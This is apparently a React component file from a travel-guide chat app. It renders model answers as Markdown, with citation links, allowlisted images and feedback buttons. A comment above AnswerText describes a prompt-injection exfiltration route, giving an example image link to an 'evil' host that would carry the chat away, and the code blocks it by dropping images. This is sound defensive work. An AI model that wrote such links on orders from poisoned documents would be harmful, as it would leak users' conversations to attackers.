import Markdown from 'react-markdown';
import { failureText, statusText } from './i18n/failure-text.ts';
import { useLanguage, useMessages } from './i18n/language.ts';
import type { Language } from './i18n/languages.ts';
import { cityName } from './i18n/places.ts';
import { IMAGE_PREFIX, mediaUrl, placeImages, type ImageRef } from './image-markers.ts';
import type { Message } from './useChat.ts';

type Props = {
  message: Message;
  onRate: (value: 0 | 1) => void;
};

// The model cites a guide as [france_paris.md]. Turn that into a link to "#cite-<file>" so the
// renderer below can show the city's name, in the interface language, instead of a file name.
const CITATION = /\[([\w-]+\.md(?:\s*,\s*[\w-]+\.md)*)\]/g;
const CITE_PREFIX = '#cite-';

const linkCitations = (text: string, language: Language) =>
  text.replace(CITATION, (_match, list: string) =>
    list
      .split(/\s*,\s*/)
      .map((source) => `[${cityName(source, language)}](${CITE_PREFIX}${source})`)
      .join(' '),
  );

function AnswerImage({ image }: { image: ImageRef }) {
  return (
    <span className="answer-image" role="figure" aria-label={image.alt}>
      <img
        src={mediaUrl(image, 1200)}
        srcSet={`${mediaUrl(image, 480)} 480w, ${mediaUrl(image, 1200)} 1200w`}
        sizes="(max-width: 700px) 100vw, 640px"
        width={image.width}
        height={image.height}
        alt={image.alt}
        loading="lazy"
        decoding="async"
      />
      {image.alt && <span className="caption">{image.alt}</span>}
    </span>
  );
}

type AnswerTextProps = {
  text: string;
  images?: ImageRef[];
};

// react-markdown renders Markdown without raw HTML, so a <script> in a document can't run.
// Never add rehype-raw or dangerouslySetInnerHTML here.
// Markdown images are dropped: a poisoned document could make the model write
// ![](https://evil/?q=<chat>), and the browser would load it on its own, sending the chat away.
// Our own pictures come only from the allowlist, through placeImages, as <AnswerImage>.
// Links need a click, and open in a new tab without access to this page.
export function AnswerText({ text, images }: AnswerTextProps) {
  const language = useLanguage();
  const { text: placed, shown } = placeImages(text, images);
  return (
    <div className="answer-text">
      <Markdown
        disallowedElements={['img']}
        components={{
          a: ({ href, title, children }) => {
            // Pure on purpose: StrictMode renders this twice. placeImages already defused links the
            // model wrote, so an #image- link here is ours; shown is checked again all the same
            if (href?.startsWith(IMAGE_PREFIX)) {
              const image = shown.get(Number(href.slice(IMAGE_PREFIX.length)));
              return image ? <AnswerImage image={image} /> : <span>{children}</span>;
            }
            if (href?.startsWith(CITE_PREFIX)) {
              const source = href.slice(CITE_PREFIX.length);
              return (
                <cite className="cite" title={source}>
                  {children}
                </cite>
              );
            }
            return (
              <a href={href} title={title} target="_blank" rel="noopener noreferrer">
                {children}
              </a>
            );
          },
        }}
      >
        {linkCitations(placed, language)}
      </Markdown>
    </div>
  );
}

export function MessageView({ message: m, onRate }: Props) {
  const t = useMessages();
  if (m.role === 'user') {
    return (
      <article className="question">
        <p>{m.text}</p>
      </article>
    );
  }
  return (
    <article className="answer" aria-busy={Boolean(m.status)}>
      {m.text && <AnswerText text={m.text} images={m.images} />}
      {m.stopped && <p className="stopped">{t.chat.stopped}</p>}
      {m.status && <p className="status">{statusText(t, m.status)}</p>}
      {m.error && (
        <p className="error" role="alert">
          {failureText(t, m.error)}
        </p>
      )}
      {m.traceId && (
        <div className="feedback" role="group" aria-label={t.chat.feedback}>
          <button
            aria-label={t.chat.useful}
            aria-pressed={m.feedback === 1}
            disabled={m.feedback !== undefined}
            onClick={() => onRate(1)}
          >
            👍
          </button>
          <button
            aria-label={t.chat.notUseful}
            aria-pressed={m.feedback === 0}
            disabled={m.feedback !== undefined}
            onClick={() => onRate(0)}
          >
            👎
          </button>
        </div>
      )}
    </article>
  );
}
